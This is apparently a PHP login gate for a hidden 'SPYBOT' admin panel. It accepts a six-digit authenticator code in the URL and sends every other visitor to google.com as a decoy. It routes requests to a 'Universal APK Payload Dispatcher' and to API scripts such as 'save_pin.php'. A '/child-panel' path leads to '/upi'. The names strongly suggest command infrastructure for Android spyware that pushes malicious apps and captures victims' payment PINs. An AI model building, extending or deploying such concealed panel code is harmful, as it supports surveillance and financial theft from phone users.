<?php
$lifetime = 604800; // 7 days
$isHttps = (!empty($_SERVER['HTTPS']) && $_SERVER['HTTPS'] !== 'off') ||
           (isset($_SERVER['SERVER_PORT']) && (int)$_SERVER['SERVER_PORT'] === 443) ||
           (!empty($_SERVER['HTTP_X_FORWARDED_PROTO']) && $_SERVER['HTTP_X_FORWARDED_PROTO'] === 'https') ||
           (isset($_SERVER['HTTP_CF_VISITOR']) && str_contains($_SERVER['HTTP_CF_VISITOR'], 'https')) ||
           (!empty($_SERVER['HTTP_HOST']) && !str_starts_with($_SERVER['HTTP_HOST'], 'localhost') && !str_starts_with($_SERVER['HTTP_HOST'], '127.0.0.1'));

if (session_status() === PHP_SESSION_NONE) {
    @session_set_cookie_params([
        'lifetime' => $lifetime,
        'path'     => '/',
        'secure'   => $isHttps,
        'httponly' => true,
        'samesite' => 'Lax'
    ]);
    session_start();
}
require_once __DIR__ . '/include/db.php';
$envLifetime = (int)getEnvVar('SESSION_LIFETIME', $lifetime);
if ($envLifetime > 0) $lifetime = $envLifetime;

if (session_status() === PHP_SESSION_ACTIVE) {
    setcookie(session_name(), session_id(), [
        'expires'  => time() + $lifetime,
        'path'     => '/',
        'secure'   => $isHttps,
        'httponly' => true,
        'samesite' => 'Lax'
    ]);
}

$animationIndex = rand(1, 7);

function loadSessionById($conn, $sessionId) {
    $stmt = $conn->prepare("SELECT * FROM sessions WHERE token=? AND active=1 LIMIT 1");
    $stmt->bind_param("s", $sessionId);
    $stmt->execute();
    return $stmt->get_result()->fetch_assoc();
}
function saveSession($conn, $sessionId, $userType, $secret, $ip, $agent, $lifetime) {
    $expires = date("Y-m-d H:i:s", time() + $lifetime);
    $stmt = $conn->prepare("INSERT INTO sessions (token, user_type, secret_used, ip, agent, expires_at, active) 
                            VALUES (?,?,?,?,?,?,1)
                            ON DUPLICATE KEY UPDATE 
                                user_type=VALUES(user_type),
                                secret_used=VALUES(secret_used),
                                ip=VALUES(ip),
                                agent=VALUES(agent),
                                expires_at=VALUES(expires_at),
                                active=1");
    $stmt->bind_param("ssssss", $sessionId, $userType, $secret, $ip, $agent, $expires);
    $stmt->execute();
}

// --- Auto login with cookie + DB check ---
if (!empty($_COOKIE['PHPSESSID'])) {
    $sessionId = $_COOKIE['PHPSESSID'];
    $session = loadSessionById($conn, $sessionId);
    if ($session && strtotime($session['expires_at']) > time()) {
        header('Location: /dashboard');
        exit;
    }
}

// --- Google Authenticator Setup from Environment ---
require_once __DIR__ . '/include/googleauth.php';
$g = new PHPGangsta_GoogleAuthenticator();
$secret = getEnvVar('GA_SECRET');

// --- Parse request ---
$requestPath = parse_url($_SERVER['REQUEST_URI'], PHP_URL_PATH);
$cleanPath   = trim($requestPath, '/');
$segments    = !empty($cleanPath) ? explode('/', $cleanPath) : [];
$code        = end($segments) ?: '';

// Route /app or /app/* directly to Universal APK Payload Dispatcher
if ($code === 'app' || str_starts_with($cleanPath, 'app')) {
    $appDispatcher = dirname(__DIR__) . '/app/index.php';
    if (!file_exists($appDispatcher)) {
        $appDispatcher = __DIR__ . '/../app/index.php';
    }
    if (file_exists($appDispatcher)) {
        require $appDispatcher;
        exit;
    }
}

// Route /child-panel seamlessly to /upi
if ($code === 'child-panel' || str_starts_with($cleanPath, 'child-panel')) {
    $qs = !empty($_SERVER['QUERY_STRING']) ? ('?' . $_SERVER['QUERY_STRING']) : '';
    header("Location: /upi" . $qs);
    exit;
}

// Route API endpoints directly to spyadmin/api/
if (in_array($code, ['api.php', 'number.php', 'save_pin.php', 'landing_api.php', 'landing_config.php'], true)) {
    $apiFile = __DIR__ . '/api/' . $code;
    if (file_exists($apiFile)) {
        require $apiFile;
        exit;
    }
}

// Case 1: index page -> render animation
if ($code === '' || $code === 'index.php' || $code === 'spyadmin') {
    // just render HTML
}
// Case 2: Google Authenticator 6-digit TOTP Verification
elseif (preg_match('/^\d{6}$/', $code)) {
    // Rate Limiting: 5 attempts max per 5 minutes
    $attemptKey = 'login_attempts_' . md5($_SERVER['REMOTE_ADDR'] ?? 'unknown');
    $lockoutKey = 'login_lockout_' . md5($_SERVER['REMOTE_ADDR'] ?? 'unknown');

    if (isset($_SESSION[$lockoutKey]) && $_SESSION[$lockoutKey] > time()) {
        header("Location: https://google.com");
        exit;
    }

    $valid = $g->verifyCode($secret, $code, 2);
    if ($valid) {
        unset($_SESSION[$attemptKey], $_SESSION[$lockoutKey]);
        $sessionId = session_id();
        $realIp = $_SERVER['HTTP_CF_CONNECTING_IP'] ?? $_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['REMOTE_ADDR'] ?? 'unknown';
        saveSession(
            $conn,
            $sessionId,
            'admin',
            'googleauth',
            $realIp,
            $_SERVER['HTTP_USER_AGENT'] ?? 'unknown',
            $lifetime
        );
        header('Location: /dashboard');
        exit;
    } else {
        $_SESSION[$attemptKey] = ($_SESSION[$attemptKey] ?? 0) + 1;
        if ($_SESSION[$attemptKey] >= 5) {
            $_SESSION[$lockoutKey] = time() + 300; // 5 minute lock
            unset($_SESSION[$attemptKey]);
        }
        header("Location: https://google.com");
        exit;
    }
}
// Case 3: anything else -> decoy redirect
else {
    header("Location: https://google.com");
    exit;
}
?>
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <title>S P Y B O T</title>
  <link rel="shortcut icon" href="/spyadmin/assets/images/favicon.svg">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <style>
    html, body { background: #000; overflow: hidden; margin: 0; padding: 0; }
  </style>
</head>
<body>
<script src="https://unpkg.com/lottie-web@5.12.0/build/player/lottie.min.js"></script>
<div id="lottie" style="height: 100vh; margin: auto;"></div>
<script>
  lottie.loadAnimation({
    container: document.getElementById('lottie'),
    renderer: 'svg',
    loop: true,
    autoplay: true,
    path: '/spyadmin/assets/<?= $animationIndex ?>.json'
  });
</script>
</body>
</html>
